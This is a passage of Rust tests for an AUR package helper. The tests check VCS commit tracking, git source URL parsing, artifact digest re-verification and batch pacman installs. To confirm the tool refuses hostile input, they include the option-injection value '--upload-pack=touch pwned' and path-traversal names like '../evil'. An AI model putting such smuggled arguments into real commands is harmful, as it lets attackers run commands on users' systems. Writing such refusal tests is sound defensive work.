//! Generator N: batch-then-install updates + VCS commit tracking.
//!
//! Hermetic coverage by layer:
//! - Pure `aur` helpers: `git ls-remote` HEAD parsing, PKGBUILD git
//!   source URL extraction, the VCS decision table, the VCS HEAD store
//!   (explicit-base, atomic, beside — never inside — the staged cache),
//!   retained-run-dir naming, and the batch summary accounting
//!   (`BatchUpdateSummary`: ready/installed/skipped/failed transitions,
//!   downgrade-shaped reported-but-never-installed, counts line).
//! - `makepkg::retain_artifacts`: validated artifacts copied to the
//!   retained area (the batch installs the copies it inspected).
//! - `pacman::install_argv`: many artifacts ride ONE `pacman -U`.
//! - Lib-level wiremock flow (update_tests pattern): a `-git` candidate
//!   whose staged PKGBUILD points at a real local git repo resolves
//!   HEAD via `git ls-remote`; stored == current decides *unchanged*
//!   (the update flow skips before any diff/build), stored != current
//!   decides *changed* (proceeds).
//! - Binary e2e where feasible without tool seams: single `build`
//!   prompt-decline (split preserved: same prompt, no baseline write),
//!   single `build` blocked exit 10, and an `update` smoke run. A full
//!   binary batch-install e2e needs fake `pacman -Qm`/`sudo`/`makepkg`
//!   binaries; tool resolution prefers fixed `/usr/bin` paths when
//!   present, then falls back to absolute PATH entries (K item 2).
#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    reason = "test constants and fixtures are valid by construction"
)]
use lar_lib::{aur, makepkg, pacman};
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

fn commit40(prefix: &str) -> String {
    let mut s = prefix.repeat(40);
    s.truncate(40);
    s
}

// --- git ls-remote parsing ---------------------------------------------------

#[test]
fn parse_ls_remote_head_picks_head_line() {
    let head = commit40("a");
    let out = format!("{head}\tHEAD\n");
    assert_eq!(
        aur::parse_ls_remote_head(&out).as_deref(),
        Some(head.as_str())
    );

    // HEAD later than other refs; only the HEAD line counts.
    let main = commit40("b");
    let out = format!("{main}\trefs/heads/main\n{head}\tHEAD\n{main}\trefs/tags/v1\n");
    assert_eq!(
        aur::parse_ls_remote_head(&out).as_deref(),
        Some(head.as_str())
    );

    // Spaces instead of a tab are the same token shape.
    let out = format!("{head}  HEAD\n");
    assert_eq!(
        aur::parse_ls_remote_head(&out).as_deref(),
        Some(head.as_str())
    );
}

#[test]
fn parse_ls_remote_head_rejects_non_head_and_short_shas() {
    let main = commit40("b");
    // No HEAD ref at all.
    assert_eq!(
        aur::parse_ls_remote_head(&format!("{main}\trefs/heads/main\n")),
        None
    );
    // HEAD with a non-commit token (abbreviation, garbage, empty side).
    assert_eq!(aur::parse_ls_remote_head("deadbeef\tHEAD\n"), None);
    assert_eq!(aur::parse_ls_remote_head("not-a-sha\tHEAD\n"), None);
    assert_eq!(aur::parse_ls_remote_head("\tHEAD\n"), None);
    assert_eq!(aur::parse_ls_remote_head(""), None);
    assert_eq!(aur::parse_ls_remote_head("garbage line\n"), None);
    // SHA-256-length repos are full commits too.
    let head64 = commit40("c").repeat(2)[..64].to_owned();
    assert_eq!(head64.len(), 64);
    let out = format!("{head64}\tHEAD\n");
    assert_eq!(
        aur::parse_ls_remote_head(&out).as_deref(),
        Some(head64.as_str())
    );
}

// --- PKGBUILD git source URL extraction --------------------------------------

#[test]
fn vcs_repo_url_from_source_table() {
    let cases: &[(&str, Option<&str>)] = &[
        (
            "git+https://github.com/foo/bar.git",
            Some("https://github.com/foo/bar.git"),
        ),
        (
            "git+https://github.com/foo/bar.git#branch=main",
            Some("https://github.com/foo/bar.git"),
        ),
        (
            "bar.tar.gz::git+https://github.com/foo/bar.git#tag=v1",
            Some("https://github.com/foo/bar.git"),
        ),
        (
            "git+ssh://git@github.com/foo/bar.git",
            Some("ssh://git@github.com/foo/bar.git"),
        ),
        (
            "git+file:///srv/repos/bar.git",
            Some("file:///srv/repos/bar.git"),
        ),
        (
            "git://github.com/foo/bar.git",
            Some("git://github.com/foo/bar.git"),
        ),
        (
            "git+git@github.com:foo/bar.git",
            Some("git@github.com:foo/bar.git"),
        ),
        // Not git sources.
        ("https://example.com/foo-1.0.tar.gz", None),
        ("fix-crash.patch", None),
        ("renamed.tar.gz::https://example.com/other.tar.gz", None),
        ("", None),
        // Unresolvable / unsafe shapes.
        ("git+https://example.com/$pkgname.git", None),
        ("git+https://exa mple.com/bar.git", None),
        ("git+-https://example.com/bar.git", None),
        ("git+https://", None),
        ("git+", None),
    ];
    for (source, want) in cases {
        assert_eq!(
            aur::vcs_repo_url_from_source(source).as_deref(),
            *want,
            "source={source:?}"
        );
    }
}

#[test]
fn vcs_repo_url_picks_first_git_source() {
    let sources = vec![
        "https://example.com/foo-1.0.tar.gz".to_owned(),
        "git+https://github.com/foo/bar.git#branch=dev".to_owned(),
        "git+https://github.com/other/repo.git".to_owned(),
    ];
    assert_eq!(
        aur::vcs_repo_url(&sources).as_deref(),
        Some("https://github.com/foo/bar.git")
    );
    assert_eq!(aur::vcs_repo_url(&[]), None);
    assert_eq!(
        aur::vcs_repo_url(&["https://example.com/x.tar.gz".to_owned()]),
        None
    );
}

#[test]
fn vcs_candidate_names_are_git_and_vcs_suffixes_only() {
    assert!(aur::is_vcs_candidate_name("demo-git"));
    assert!(aur::is_vcs_candidate_name("demo-vcs"));
    assert!(aur::is_vcs_candidate_name("foo-bar-git"));
    assert!(!aur::is_vcs_candidate_name("demo-gitbar"));
    assert!(!aur::is_vcs_candidate_name("demo-vcs-bin"));
    assert!(!aur::is_vcs_candidate_name("git"));
    assert!(!aur::is_vcs_candidate_name("demo-svn"));
    assert!(!aur::is_vcs_candidate_name("demo"));
}

// --- VCS decision table + short form ------------------------------------------

#[test]
fn vcs_decision_table() {
    let cur = commit40("a");
    let old = commit40("b");
    assert_eq!(
        aur::decide_vcs(Some(&cur), Some(&cur)),
        aur::VcsDecision::Unchanged {
            commit: cur.clone()
        },
        "same only when stored == current"
    );
    assert_eq!(
        aur::decide_vcs(Some(&old), Some(&cur)),
        aur::VcsDecision::Changed {
            stored: old.clone(),
            current: cur.clone()
        }
    );
    assert_eq!(
        aur::decide_vcs(None, Some(&cur)),
        aur::VcsDecision::NoRecord {
            current: cur.clone()
        }
    );
    // ls-remote failure (no current) never looks unchanged.
    assert_eq!(aur::decide_vcs(Some(&cur), None), aur::VcsDecision::Unknown);
    assert_eq!(aur::decide_vcs(None, None), aur::VcsDecision::Unknown);
    // Blank stored records count as no record.
    assert_eq!(
        aur::decide_vcs(Some("  "), Some(&cur)),
        aur::VcsDecision::NoRecord {
            current: cur.clone()
        }
    );
    assert_eq!(
        aur::decide_vcs(Some(""), Some(&cur)),
        aur::VcsDecision::NoRecord {
            current: cur.clone()
        }
    );
}

#[test]
fn short_commit_takes_seven_chars() {
    let head = commit40("abcdef0123456789");
    assert_eq!(aur::short_commit(&head), &head[..7]);
    assert_eq!(aur::short_commit("abc"), "abc");
    assert_eq!(aur::short_commit(""), "");
}

// --- VCS HEAD store (explicit base, beside the cache) --------------------------

#[test]
fn vcs_head_store_roundtrip_beside_cache_tree() {
    let base = tempfile::tempdir().unwrap();
    let head = commit40("d");
    assert_eq!(aur::read_vcs_head_at(base.path(), "demo-git"), None);

    aur::record_vcs_head_at(base.path(), "demo-git", &head).unwrap();
    assert_eq!(
        aur::read_vcs_head_at(base.path(), "demo-git").as_deref(),
        Some(head.as_str())
    );

    // The record is a sibling FILE of the per-package cache directory,
    // and a staged-tree rewrite (cache_staged_at) neither wipes it nor
    // absorbs it into the tree.
    let sibling = base
        .path()
        .join(format!("{}.vcs-head", aur::cache_file_name("demo-git")));
    assert!(sibling.is_file(), "sibling record at {sibling:?}");

    let staged = vec![
        ("PKGBUILD".to_owned(), b"pkgname=demo-git\n".to_vec()),
        ("helper.sh".to_owned(), b"echo hi\n".to_vec()),
    ];
    aur::cache_staged_at(base.path(), "demo-git", &staged).unwrap();
    assert_eq!(
        aur::read_vcs_head_at(base.path(), "demo-git").as_deref(),
        Some(head.as_str()),
        "HEAD record must survive a cache tree rewrite"
    );
    let tree = aur::read_cached_staged_at(base.path(), "demo-git").unwrap();
    let names: Vec<&str> = tree.iter().map(|(n, _)| n.as_str()).collect();
    assert_eq!(names, vec!["PKGBUILD", "helper.sh"], "record not in tree");

    // Overwrite + invalid-record refusal leaves the old record intact.
    let head2 = commit40("e");
    aur::record_vcs_head_at(base.path(), "demo-git", &head2).unwrap();
    assert_eq!(
        aur::read_vcs_head_at(base.path(), "demo-git").as_deref(),
        Some(head2.as_str())
    );
    assert!(aur::record_vcs_head_at(base.path(), "demo-git", "not-a-commit").is_err());
    assert_eq!(
        aur::read_vcs_head_at(base.path(), "demo-git").as_deref(),
        Some(head2.as_str()),
        "a refused record must not clobber the stored HEAD"
    );
}

#[test]
fn vcs_head_store_corrupt_record_reads_as_no_record() {
    let base = tempfile::tempdir().unwrap();
    let sibling = base
        .path()
        .join(format!("{}.vcs-head", aur::cache_file_name("demo-vcs")));
    std::fs::write(&sibling, "garbage-not-a-commit\n").unwrap();
    assert_eq!(aur::read_vcs_head_at(base.path(), "demo-vcs"), None);
    std::fs::write(&sibling, "\n\n").unwrap();
    assert_eq!(aur::read_vcs_head_at(base.path(), "demo-vcs"), None);
}

// --- F9: VCS record bound to the built PKGBUILD --------------------------------

#[test]
fn vcs_record_head_binds_to_built_pkgbuild() {
    let plan_head = commit40("a");
    let built_head = commit40("b");
    // Same PKGBUILD hash: plan resolution is the built resolution.
    assert_eq!(
        aur::vcs_record_head(
            Some(&plan_head),
            Some("hash-1"),
            "hash-1",
            Some(&built_head)
        )
        .as_deref(),
        Some(plan_head.as_str())
    );
    // Hash mismatch: only the built-time resolution may be recorded —
    // the plan HEAD must never be stamped onto a different build.
    let recorded = aur::vcs_record_head(
        Some(&plan_head),
        Some("hash-plan"),
        "hash-built",
        Some(&built_head),
    );
    assert_eq!(recorded.as_deref(), Some(built_head.as_str()));
    assert_ne!(recorded.as_deref(), Some(plan_head.as_str()));
    // Mismatch + no built resolution: record nothing (never the plan HEAD).
    assert_eq!(
        aur::vcs_record_head(Some(&plan_head), Some("hash-plan"), "hash-built", None),
        None
    );
    // Same hash but planning produced no HEAD: built resolution counts.
    assert_eq!(
        aur::vcs_record_head(None, Some("hash-1"), "hash-1", Some(&built_head)).as_deref(),
        Some(built_head.as_str())
    );
    // No plan hash at all: built resolution only.
    assert_eq!(
        aur::vcs_record_head(Some(&plan_head), None, "hash-built", Some(&built_head)).as_deref(),
        Some(built_head.as_str())
    );
}

#[test]
fn vcs_record_after_install_stores_built_not_plan_head() {
    // Fs-level: plan HEAD resolved from plan PKGBUILD A; the built
    // PKGBUILD B differs, so the post-install record is B's HEAD.
    let base = tempfile::tempdir().unwrap();
    let plan_head = commit40("a");
    let built_head = commit40("b");
    let decision = aur::vcs_record_head(
        Some(&plan_head),
        Some("plan-pkgbuild-hash"),
        "built-pkgbuild-hash",
        Some(&built_head),
    )
    .expect("built HEAD recorded");
    aur::record_vcs_head_at(base.path(), "demo-git", &decision).unwrap();
    let stored = aur::read_vcs_head_at(base.path(), "demo-git").unwrap();
    assert_eq!(stored, built_head);
    assert_ne!(stored, plan_head);
}

// --- F10: retained-artifact re-verification ------------------------------------

#[test]
fn retained_digest_tamper_refused_other_package_unaffected() {
    let dir = tempfile::tempdir().unwrap();
    let path_a = dir.path().join("a-1-1-any.pkg.tar.zst");
    let path_b = dir.path().join("b-1-1-any.pkg.tar.zst");
    std::fs::write(&path_a, b"good-a").unwrap();
    std::fs::write(&path_b, b"good-b").unwrap();
    let digest_a = lar_lib::package::artifacts_digest(&[(
        "a-1-1-any.pkg.tar.zst".to_owned(),
        b"good-a".to_vec(),
    )]);
    let digest_b = lar_lib::package::artifacts_digest(&[(
        "b-1-1-any.pkg.tar.zst".to_owned(),
        b"good-b".to_vec(),
    )]);

    // Untouched retained files verify against their inspection digests.
    assert!(aur::retained_artifacts_digest(&[path_a.clone(), path_b.clone()]).is_some());
    assert!(
        aur::check_retained_digest("a", Some(&digest_a), std::slice::from_ref(&path_a)).is_ok()
    );
    assert!(
        aur::check_retained_digest("b", Some(&digest_b), std::slice::from_ref(&path_b)).is_ok()
    );

    // Tamper A's retained file between build/inspection and the install
    // decision: A is refused, B is unaffected.
    std::fs::write(&path_a, b"tampered-bytes").unwrap();
    let err = aur::check_retained_digest("a", Some(&digest_a), std::slice::from_ref(&path_a))
        .unwrap_err();
    assert!(
        err.contains("retained-artifact-check-failed") && err.contains('a'),
        "{err}"
    );
    assert!(
        aur::check_retained_digest("b", Some(&digest_b), std::slice::from_ref(&path_b)).is_ok(),
        "other package must be unaffected"
    );

    // Unreadable/missing and unrecorded digests also refuse (fail-closed).
    let missing = dir.path().join("gone.pkg.tar.zst");
    let err = aur::check_retained_digest("a", Some(&digest_a), &[missing]).unwrap_err();
    assert!(err.contains("unreadable"), "{err}");
    let err = aur::check_retained_digest("a", None, std::slice::from_ref(&path_b)).unwrap_err();
    assert!(err.contains("no inspection digest"), "{err}");

    // Per-package accounting: failing A by name leaves B ready.
    let mut summary = aur::BatchUpdateSummary::default();
    for name in ["a", "b"] {
        summary.record(aur::BatchPackageResult::new(
            name,
            "1.0-1",
            "2.0-1",
            aur::BatchOutcomeKind::ReadyToInstall,
            "",
        ));
    }
    assert!(summary.mark_ready_by_name(
        "a",
        aur::BatchOutcomeKind::Failed,
        "retained-artifact-check-failed"
    ));
    assert_eq!(summary.failed(), 1);
    assert_eq!(summary.ready_count(), 1);
    assert_eq!(summary.results[1].name, "b");
}

// --- retained run dir naming ----------------------------------------------------

#[test]
fn retained_run_dir_sanitizes_and_stays_under_updates() {
    let base = Path::new("/cache/lar/pkgbuild");
    let normal = aur::retained_run_dir_at(base, "4242-123456789");
    assert_eq!(normal, base.join("updates").join("4242-123456789"));
    for sneaky in ["../evil", "..", ".", "", "a/b\\c", "/abs/path"] {
        let dir = aur::retained_run_dir_at(base, sneaky);
        assert!(
            dir.starts_with(base.join("updates")),
            "{sneaky:?} -> {dir:?} must stay under updates/"
        );
        assert!(
            !dir.components()
                .any(|c| matches!(c, std::path::Component::ParentDir)),
            "{sneaky:?} -> {dir:?} must not contain .."
        );
        assert_ne!(
            dir.file_name().map(|n| n.to_string_lossy().into_owned()),
            Some("..".to_owned()),
            "{sneaky:?} must not collapse to a bare .. segment"
        );
    }
    assert_eq!(aur::retained_run_dir_at(base, "").file_name().unwrap(), "_");
}

// --- batch summary accounting -----------------------------------------------------

fn result(name: &str, kind: aur::BatchOutcomeKind, detail: &str) -> aur::BatchPackageResult {
    aur::BatchPackageResult::new(name, "1.0-1", "2.0-1", kind, detail)
}

#[test]
fn batch_summary_counts_and_ready_transitions() {
    let mut summary = aur::BatchUpdateSummary::default();
    summary.record(result(
        "good",
        aur::BatchOutcomeKind::ReadyToInstall,
        "root findings: setuid [/usr/bin/good]",
    ));
    summary.record(result(
        "badbuild",
        aur::BatchOutcomeKind::Failed,
        "build failed",
    ));
    summary.record(result(
        "nope",
        aur::BatchOutcomeKind::Skipped,
        "declined at prompt",
    ));
    assert_eq!(summary.ready_count(), 1);
    assert!(summary.has_ready());
    assert_eq!(summary.updated(), 0);
    assert_eq!(summary.skipped(), 1);
    assert_eq!(summary.failed(), 1);

    summary.mark_ready(aur::BatchOutcomeKind::Installed, "");
    assert_eq!(summary.updated(), 1);
    assert_eq!(summary.ready_count(), 0);
    assert!(!summary.has_ready());
    assert_eq!(
        summary.counts_line(),
        "update: 1 updated, 1 skipped, 1 failed"
    );
    // The failed package keeps its own detail; only ready rows moved.
    let bad = summary
        .results
        .iter()
        .find(|r| r.name == "badbuild")
        .unwrap();
    assert_eq!(bad.kind, aur::BatchOutcomeKind::Failed);
    assert_eq!(bad.detail, "build failed");
}

#[test]
fn batch_summary_decline_marks_ready_skipped_not_failed() {
    // Mirrors the summary-decline path: user choice, artifacts kept,
    // the run does not fail on it.
    let mut summary = aur::BatchUpdateSummary::default();
    summary.record(result("good", aur::BatchOutcomeKind::ReadyToInstall, ""));
    summary.mark_ready(
        aur::BatchOutcomeKind::Skipped,
        "declined at the summary confirm",
    );
    assert_eq!(summary.skipped(), 1);
    assert_eq!(summary.failed(), 0);
    assert_eq!(summary.updated(), 0);
    let lines = summary.summary_lines();
    assert!(
        lines
            .iter()
            .any(|l| l.contains("good 1.0-1 -> 2.0-1: skipped")),
        "{lines:?}"
    );
}

#[test]
fn batch_summary_install_failure_marks_ready_failed() {
    let mut summary = aur::BatchUpdateSummary::default();
    summary.record(result("good", aur::BatchOutcomeKind::ReadyToInstall, ""));
    summary.record(result(
        "also-good",
        aur::BatchOutcomeKind::ReadyToInstall,
        "",
    ));
    summary.mark_ready(
        aur::BatchOutcomeKind::Failed,
        "batch install failed: pacman -U exited 1",
    );
    assert_eq!(summary.failed(), 2);
    assert_eq!(summary.updated(), 0);
}

#[test]
fn batch_summary_downgrade_shaped_reported_never_installed() {
    // Detection is the existing helper; the summary must surface the
    // package without ever making it installable.
    let installed = vec![
        ("bump".to_owned(), "1.0-1".to_owned()),
        ("reverted".to_owned(), "2.0-1".to_owned()),
    ];
    let mut remote: HashMap<String, String> = HashMap::new();
    remote.insert("bump".to_owned(), "2.0-1".to_owned());
    remote.insert("reverted".to_owned(), "1.0-1".to_owned());
    let plan = aur::plan_updates(&installed, &remote);
    assert!(
        plan.iter().all(|c| c.name == "bump"),
        "downgrade-shaped package must not be a candidate: {plan:?}"
    );
    let downgrades = aur::downgrade_shaped(&installed, &remote);
    assert_eq!(downgrades.len(), 1);

    let mut summary = aur::BatchUpdateSummary::default();
    summary.record(result("bump", aur::BatchOutcomeKind::ReadyToInstall, ""));
    summary.record_downgrade_shaped(&downgrades);
    assert_eq!(summary.downgrades(), 1);
    assert_eq!(summary.ready_count(), 1, "downgrade is never ready");
    summary.mark_ready(aur::BatchOutcomeKind::Installed, "");
    assert_eq!(summary.updated(), 1, "only the real candidate installs");
    let down = summary
        .results
        .iter()
        .find(|r| r.name == "reverted")
        .unwrap();
    assert_eq!(down.kind, aur::BatchOutcomeKind::DowngradeShaped);
    let lines = summary.summary_lines();
    assert!(
        lines.iter().any(|l| {
            l.contains("reverted installed 2.0-1 > AUR 1.0-1")
                && l.contains("(downgrade-shaped; not updating)")
        }),
        "{lines:?}"
    );
    assert_eq!(summary.failed(), 0, "downgrade reporting is not a failure");
}

#[test]
fn batch_summary_lines_cover_vcs_unchanged_and_ready_findings() {
    let head = commit40("f");
    let mut summary = aur::BatchUpdateSummary::default();
    summary.record(aur::BatchPackageResult::new(
        "demo-git",
        "1.0-1",
        "2.0-1",
        aur::BatchOutcomeKind::VcsUnchanged,
        head.clone(),
    ));
    summary.record(result(
        "privileged",
        aur::BatchOutcomeKind::ReadyToInstall,
        "root findings: privileged-1.0-1-any.pkg.tar.zst: setuid [/usr/bin/privileged]",
    ));
    let lines = summary.summary_lines();
    assert_eq!(lines[0], "update summary:");
    let vcs_line = lines.iter().find(|l| l.contains("demo-git")).unwrap();
    assert!(
        vcs_line.contains(&format!(
            "up to date (commit {} unchanged)",
            aur::short_commit(&head)
        )),
        "{vcs_line}"
    );
    let ready_line = lines.iter().find(|l| l.contains("privileged")).unwrap();
    assert!(
        ready_line.contains("built (ready to install)"),
        "{ready_line}"
    );
    assert!(
        ready_line.contains("setuid [/usr/bin/privileged]"),
        "{ready_line}"
    );
    // VCS-unchanged counts as skipped, never as updated/failed.
    assert_eq!(summary.skipped(), 1);
    assert_eq!(summary.failed(), 0);
}

// --- one pacman -U for the whole batch ---------------------------------------------

#[test]
fn batch_install_argv_is_one_u_with_all_artifacts() {
    // Two packages, three artifacts: still exactly one -U token, every
    // artifact on that single argv (the batch transaction shape).
    let files = vec![
        PathBuf::from("/retained/run/pkg-a-1.0-1-any.pkg.tar.zst"),
        PathBuf::from("/retained/run/pkg-b-2.0-1-any.pkg.tar.zst"),
        PathBuf::from("/retained/run/pkg-b-helper-2.0-1-any.pkg.tar.zst"),
    ];
    let argv = pacman::install_argv("sudo", &files).unwrap();
    assert_eq!(argv[..4], ["sudo", "pacman", "-U", "--noconfirm"]);
    assert_eq!(
        argv.iter().filter(|a| *a == "-U").count(),
        1,
        "exactly one -U in the batch argv: {argv:?}"
    );
    let want_tail: Vec<String> = files
        .iter()
        .map(|f| f.to_string_lossy().into_owned())
        .collect();
    assert_eq!(argv[4..].to_vec(), want_tail);
    assert!(argv.iter().all(|a| a != "-n"));
}

// --- retain_artifacts -----------------------------------------------------------------

#[test]
fn retain_artifacts_copies_bytes_to_retained_names() {
    let src = tempfile::tempdir().unwrap();
    let a = src.path().join("demo-1.0-1-any.pkg.tar.zst");
    let b = src.path().join("demo-helper-1.0-1-any.pkg.tar.zst");
    std::fs::write(&a, b"alpha-bytes").unwrap();
    std::fs::write(&b, b"beta\x00bytes").unwrap();
    let dest = src.path().join("run").join("demo-dir");

    let retained = makepkg::retain_artifacts(&[a.clone(), b.clone()], &dest).unwrap();
    assert_eq!(
        retained,
        vec![
            dest.join("demo-1.0-1-any.pkg.tar.zst"),
            dest.join("demo-helper-1.0-1-any.pkg.tar.zst")
        ]
    );
    assert_eq!(std::fs::read(&retained[0]).unwrap(), b"alpha-bytes");
    assert_eq!(std::fs::read(&retained[1]).unwrap(), b"beta\x00bytes");
    assert!(a.is_file() && b.is_file(), "sources stay for the build dir");
}

#[test]
fn retain_artifacts_refuses_symlink_source_and_name_collision() {
    use std::os::unix::fs::symlink;
    let src = tempfile::tempdir().unwrap();
    let real = src.path().join("real.tar.zst");
    std::fs::write(&real, b"x").unwrap();
    let linked = src.path().join("demo-1.0-1-any.pkg.tar.zst");
    symlink(&real, &linked).unwrap();
    let dest = src.path().join("retained");
    let err = makepkg::retain_artifacts(&[linked], &dest).unwrap_err();
    assert!(err.to_string().contains("not a regular file"), "{err}");

    // Two same-named artifacts from different dirs collide in the set.
    let other = src.path().join("other");
    std::fs::create_dir_all(&other).unwrap();
    let a1 = src.path().join("same-1.0-1-any.pkg.tar.zst");
    let a2 = other.join("same-1.0-1-any.pkg.tar.zst");
    std::fs::write(&a1, b"1").unwrap();
    std::fs::write(&a2, b"2").unwrap();
    let err = makepkg::retain_artifacts(&[a1, a2], &dest).unwrap_err();
    assert!(err.to_string().contains("duplicate"), "{err}");
}

// --- real git ls-remote against a local repo --------------------------------------------

fn git_stdout(repo: &Path, args: &[&str]) -> Option<String> {
    let out = Command::new("git")
        .arg("-C")
        .arg(repo)
        .args(args)
        .output()
        .ok()?;
    out.status
        .success()
        .then(|| String::from_utf8_lossy(&out.stdout).trim().to_owned())
}

/// Creates a one-commit local git repo; `None` when git is unavailable
/// on this host (the lib spawn itself resolves `/usr/bin/git` when
/// present — the empirical lane on hosts without it).
fn make_local_git_repo() -> Option<(tempfile::TempDir, String)> {
    let dir = tempfile::tempdir().unwrap();
    let probe = Command::new("git")
        .arg("--version")
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .status();
    if !matches!(probe, Ok(s) if s.success()) {
        return None;
    }
    let repo = dir.path().join("repo");
    std::fs::create_dir_all(&repo).unwrap();
    for args in [
        vec!["init", "-q"],
        vec!["config", "user.email", "lar-test@example.com"],
        vec!["config", "user.name", "LAR Test"],
    ] {
        git_stdout(&repo, &args)?;
    }
    std::fs::write(repo.join("file.txt"), "hello\n").unwrap();
    git_stdout(&repo, &["add", "file.txt"])?;
    git_stdout(&repo, &["commit", "-q", "-m", "init"])?;
    let head = git_stdout(&repo, &["rev-parse", "HEAD"])?;
    Some((dir, head))
}

/// Percent-encodes the spaces a temp path under this workspace may
/// contain, for use in a `file://` source URL.
fn file_url(path: &Path) -> String {
    format!("file://{}", path.to_string_lossy().replace(' ', "%20"))
}

#[tokio::test]
async fn ls_remote_head_resolves_local_repo_and_fails_loudly() {
    let Some((dir, head)) = make_local_git_repo() else {
        return; // no git on this host: nothing to resolve against
    };
    let url = file_url(&dir.path().join("repo"));
    let resolved = aur::ls_remote_head(&url, 10).await.unwrap();
    assert_eq!(resolved, head);
    assert_eq!(
        aur::decide_vcs(Some(&head), Some(&resolved)),
        aur::VcsDecision::Unchanged {
            commit: head.clone()
        }
    );

    // Nonexistent repo: an Err the caller turns into warn+proceed.
    let missing = file_url(&dir.path().join("nope"));
    assert!(aur::ls_remote_head(&missing, 10).await.is_err());
    // Leading-dash / empty URLs are refused before any spawn.
    assert!(aur::ls_remote_head("--upload-pack=touch pwned", 10)
        .await
        .is_err());
    assert!(aur::ls_remote_head("", 10).await.is_err());
}

// Serializes the one test that touches the process-global LAR_AUR_*
// env seam (the update_tests F18 pattern).
static ENV_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

#[tokio::test]
#[allow(
    clippy::await_holding_lock,
    reason = "the env guard must span the whole seam-mutating async section (F18)"
)]
async fn vcs_plan_flow_unchanged_and_changed_against_wiremock_pkgbuild() {
    use wiremock::matchers::{method, path, query_param};
    use wiremock::{Mock, MockServer, ResponseTemplate};

    let Some((dir, head)) = make_local_git_repo() else {
        return; // no git on this host
    };
    let url = file_url(&dir.path().join("repo"));
    let pkgbuild = format!(
        "pkgname=demo-git\npkgver=1.0\npkgrel=1\narch=('any')\n\
         source=(\"demo-git::git+{url}#branch=main\")\n\
         build() {{ :; }}\npackage() {{ :; }}\n"
    );

    let _guard = ENV_LOCK.lock().unwrap();
    let server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/rpc/v5/info"))
        .respond_with(ResponseTemplate::new(200).set_body_json(serde_json::json!({
            "version": 5, "type": "info", "resultcount": 1,
            "results": [{
                "Name": "demo-git", "Version": "1.0-1",
                "PackageBase": "demo-git", "Maintainer": "someone",
                "Description": "demo git pkg", "NumVotes": 1, "Popularity": 1.0
            }]
        })))
        .mount(&server)
        .await;
    Mock::given(method("GET"))
        .and(path("/cgit/aur.git/plain/PKGBUILD"))
        .and(query_param("h", "demo-git"))
        .respond_with(ResponseTemplate::new(200).set_body_string(pkgbuild))
        .mount(&server)
        .await;

    std::env::set_var("LAR_AUR_RPC_URL", format!("{}/rpc/v5", server.uri()));
    std::env::set_var(
        "LAR_AUR_CGIT_URL",
        format!("{}/cgit/aur.git/plain", server.uri()),
    );

    // The plan-time flow the update loop runs per -vcs/-git candidate:
    // resolve base -> fetch staged PKGBUILD -> git source URL ->
    // ls-remote HEAD -> decide against the stored record. No staged
    // diff machinery is involved on the unchanged path.
    let info = aur::info_timeout("demo-git", 10).await.unwrap();
    let base = aur::base_or_name(&info);
    let raw = aur::fetch_pkgbuild_for_base_timeout(&base, 10)
        .await
        .unwrap();
    let parsed = lar_lib::pkgbuild::Pkgbuild::parse(&raw).unwrap();
    let repo_url = aur::vcs_repo_url(&parsed.sources).unwrap();
    assert_eq!(repo_url, url);
    let current = aur::ls_remote_head(&repo_url, 10).await.unwrap();
    assert_eq!(current, head);

    let store = tempfile::tempdir().unwrap();
    aur::record_vcs_head_at(store.path(), "demo-git", &head).unwrap();
    let stored = aur::read_vcs_head_at(store.path(), "demo-git");
    assert_eq!(
        aur::decide_vcs(stored.as_deref(), Some(&current)),
        aur::VcsDecision::Unchanged {
            commit: head.clone()
        },
        "unchanged HEAD decides up-to-date before any diff/build"
    );
    assert_eq!(
        aur::read_cached_staged_at(store.path(), "demo-git"),
        None,
        "the plan-time decision writes no staged baseline/diff state"
    );

    // A different stored commit is a real upstream move: proceed.
    let rival = commit40("9");
    assert_eq!(
        aur::decide_vcs(Some(&rival), Some(&current)),
        aur::VcsDecision::Changed {
            stored: rival,
            current: head.clone()
        }
    );
    // No record yet: proceed (and record only after a successful install).
    assert_eq!(
        aur::decide_vcs(None, Some(&current)),
        aur::VcsDecision::NoRecord { current: head }
    );

    std::env::remove_var("LAR_AUR_RPC_URL");
    std::env::remove_var("LAR_AUR_CGIT_URL");
}

// --- binary e2e (child env only; feasible prompts/refusals) ------------------------------

fn isolated_child(home: &Path, uri: &str) -> Command {
    let mut cmd = Command::new(env!("CARGO_BIN_EXE_lar"));
    cmd.env("HOME", home)
        .env_remove("XDG_CONFIG_HOME")
        .env_remove("XDG_DATA_HOME")
        .env_remove("XDG_CACHE_HOME")
        .env_remove("LAR_STATE_DIR")
        .env_remove("LAR_ESCALATOR")
        .env("LAR_AUR_RPC_URL", format!("{uri}/rpc/v5"))
        .env("LAR_AUR_CGIT_URL", format!("{uri}/cgit/aur.git/plain"));
    cmd
}

fn run_with_stdin(mut cmd: Command, input: &[u8]) -> std::process::Output {
    use std::io::Write as _;
    cmd.stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    let mut child = cmd.spawn().unwrap();
    child.stdin.as_mut().unwrap().write_all(input).unwrap();
    child.wait_with_output().unwrap()
}

fn combined(out: &std::process::Output) -> String {
    format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    )
}

async fn serve_pkgbuild(
    server: &wiremock::MockServer,
    name: &str,
    version: &str,
    pkgbuild: &str,
    extra_files: &[(&str, &str)],
) {
    use wiremock::matchers::{method, path, query_param};
    use wiremock::{Mock, ResponseTemplate};
    Mock::given(method("GET"))
        .and(path("/rpc/v5/info"))
        .respond_with(ResponseTemplate::new(200).set_body_json(serde_json::json!({
            "version": 5, "type": "info", "resultcount": 1,
            "results": [{
                "Name": name, "Version": version,
                "PackageBase": name, "Maintainer": "someone",
                "Description": "batch test pkg", "NumVotes": 1, "Popularity": 1.0
            }]
        })))
        .mount(server)
        .await;
    Mock::given(method("GET"))
        .and(path("/cgit/aur.git/plain/PKGBUILD"))
        .and(query_param("h", name))
        .respond_with(ResponseTemplate::new(200).set_body_string(pkgbuild.to_owned()))
        .mount(server)
        .await;
    for (file, body) in extra_files {
        Mock::given(method("GET"))
            .and(path(format!("/cgit/aur.git/plain/{file}")))
            .and(query_param("h", name))
            .respond_with(ResponseTemplate::new(200).set_body_string((*body).to_owned()))
            .mount(server)
            .await;
